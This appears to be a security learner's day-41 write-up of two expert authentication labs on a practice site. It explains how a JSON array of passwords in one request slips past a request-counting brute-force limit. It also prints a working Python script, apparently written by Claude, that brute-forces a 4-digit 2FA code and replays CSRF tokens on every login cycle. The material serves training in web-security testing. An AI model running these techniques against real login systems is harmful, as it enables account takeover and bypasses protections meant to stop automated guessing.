# Day 41: Final Two Authentication Labs, Both Expert, Authentication Section Complete (14 of 14)

- Lab: Broken brute-force protection, multiple credentials per request, solved (Expert)
- Lab: 2FA bypass using a brute-force attack, solved (Expert)

Roadmap: A07 Authentication Failures, Authentication section fully complete, 14 of 14 labs solved, none blocked.

## What I learned

### Broken brute-force protection, multiple credentials per request

The login request submits credentials as JSON, not a normal form body. Instead of sending one password guess per request, the entire candidate password list was submitted as a JSON array in a single request.

- Changed `"password": "something"` to `"password": ["123456", "password", "qwerty", ...]`, the full candidate list, all inside one request
- The server's brute-force protection almost certainly counts failed login *requests*, not failed credential *attempts*. Since this is only one request, no matter how many passwords are packed inside its array, the attempt counter never climbs at all
- The server checks the array against the stored password and returns a successful login the moment any one entry in the array matches
- One sentence: if brute-force protection only counts requests rather than individual guesses, smuggling thousands of guesses into the body of a single request walks straight past it

### 2FA bypass using a brute-force attack

Already had carlos's real username and password, just not his 4-digit 2FA code. Two wrong codes in a row logs you out completely, so a real brute force needs to log back in before continuing, and the real code also regenerates on its own periodically, so a single pass through all 10,000 isn't guaranteed to succeed.

Burp Community's Intruder throttling made this impractical the normal way, so Claude wrote a Python script to automate the same login-then-guess cycle the official solution's Burp macro does, without that artificial slowdown. Got it working after a few rounds of debugging, the most important being a missing CSRF token that caused hundreds of early attempts to silently fail with no visible error.

## The final working script

```python
import re
import requests

LAB_URL = "https://YOUR-LAB-ID.web-security-academy.net"
USERNAME = "carlos"
PASSWORD = "montoya"

session = requests.Session()


def get_hidden_fields(html):
    fields = {}
    for name, value in re.findall(
        r'<input[^>]+type=["\']hidden["\'][^>]+name=["\']([^"\']+)["\'][^>]+value=["\']([^"\']*)["\']',
        html,
    ):
        fields[name] = value
    return fields


def fresh_login():
    session.cookies.clear()
    login_page = session.get(f"{LAB_URL}/login")
    hidden = get_hidden_fields(login_page.text)
    hidden.update({"username": USERNAME, "password": PASSWORD})
    session.post(f"{LAB_URL}/login", data=hidden, allow_redirects=False)

    login2_page = session.get(f"{LAB_URL}/login2")
    return get_hidden_fields(login2_page.text)


def guess(code, hidden_fields):
    data = dict(hidden_fields)
    data["mfa-code"] = code
    resp = session.post(f"{LAB_URL}/login2", data=data, allow_redirects=False)
    location = resp.headers.get("Location", "")
    return resp.status_code == 302 and "my-account" in location


def main():
    codes = [f"{i:04d}" for i in range(10000)]
    pass_number = 1

    while True:
        print(f"Starting pass {pass_number}...")
        for code in codes:
            hidden2 = fresh_login()
            if guess(code, hidden2):
                print(f"*** SUCCESS: mfa-code = {code} ***")
                account_resp = session.get(f"{LAB_URL}/my-account", allow_redirects=True)
                print(f"[my-account] status={account_resp.status_code} url={account_resp.url}")
                return
        pass_number += 1
        print("Full pass finished, code likely rotated mid-run. Trying again...")


if __name__ == "__main__":
    main()
```

## My notes on the logic, explained simply

- `session.cookies.clear()`: wipes just the login state from one already-open connection, instead of closing it and opening a brand new one. Reusing one connection the whole time, rather than making a fresh one for every single login attempt, is a lot faster, since setting up a new secure connection from scratch is slow
- `get_hidden_fields()`: before submitting any form, read the page first and pull out every hidden value sitting in it, including a CSRF token when the page has one. A CSRF token is a random value the server hands out specifically to prove the next request actually came from a real visit to that page, not a script skipping straight to the end. Leaving it out doesn't just look careless to the server, it gets the whole request rejected outright
- The biggest lesson from today: a 400 status with `"Missing parameter 'csrf'"` means the server rejected the request entirely, before even looking at the guessed code. An earlier version of this script never sent that token at all, and ran for hundreds of attempts producing a normal-looking, climbing counter, with every single one of those attempts actually failing silently in the background. The fix was to stop and print a few real response bodies early, rather than trusting that "no crash" meant "working"
- `fresh_login()` does the full cycle every time: load the login page (to get a valid token), submit real credentials, then load the 2FA page (to get that page's own token) before guessing. This mirrors exactly what the lab's hint describes as a Burp session handling macro, just written as a plain function instead of a separate settings panel
- The outer `while True` loop just keeps starting new full passes through all 10,000 codes forever, since the real code changes on its own partway through, and there's no way to know when that happens except by eventually succeeding

## Key takeaways

- The entire Authentication section is now complete, 14 of 14 labs, spanning username enumeration by content, timing, and account locking, 2FA bypasses by direct navigation and by brute force, broken password resets, cookie cracking, and brute-force protection bypassed both through a request-counting flaw and through scripting around Burp's own limitations
- A script producing a clean, steadily climbing counter with no crashes is not proof it's actually succeeding at each step. Printing and reading a handful of real responses early is the only reliable way to catch a silent failure, like a missing CSRF token, that would otherwise look identical to slow, legitimate progress
- CSRF tokens exist specifically to make this kind of scripted automation harder. Reading them out of a page's hidden fields and sending them straight back defeats that protection, the same technique used against Day 39's lab
- Brute-force protections that count failed requests, rather than failed guesses, can be defeated entirely by packing many guesses into one request's body, whenever the data format being submitted allows it

## The flow, step by step, for memory (not the code itself)

1. **I need to know exactly what the login flow actually requires, not just what a macro recorded.** A real browser makes several requests as a side effect of how pages naturally load, but not all of them are strictly required by the server. Assuming none of them matter is just as risky as assuming all of them do, only testing reveals which is true.

2. **I need to treat the absence of an error as suspicious, not as proof of success.** A climbing attempt counter looks identical whether the script is actually working or silently failing every single time. The only way to tell is to read a real response's actual content early on.

3. **I need to give the server back exactly what it handed me, tokens included.** A CSRF token is created by the server and handed to me specifically so it can check I send that same value back. Leaving it out isn't a shortcut the server tolerates, it's exactly the kind of gap it was designed to catch.

4. **I need to confirm correctness before optimizing for speed.** Reusing one connection instead of rebuilding it every time is a reasonable speedup, but only after the basic flow is confirmed to actually be working, not before.

**The whole shape, in one line:** confirm what's actually required rather than assuming → verify real responses early instead of trusting a clean-looking counter → always supply exactly what the server expects back, tokens included → only then optimize for speed.
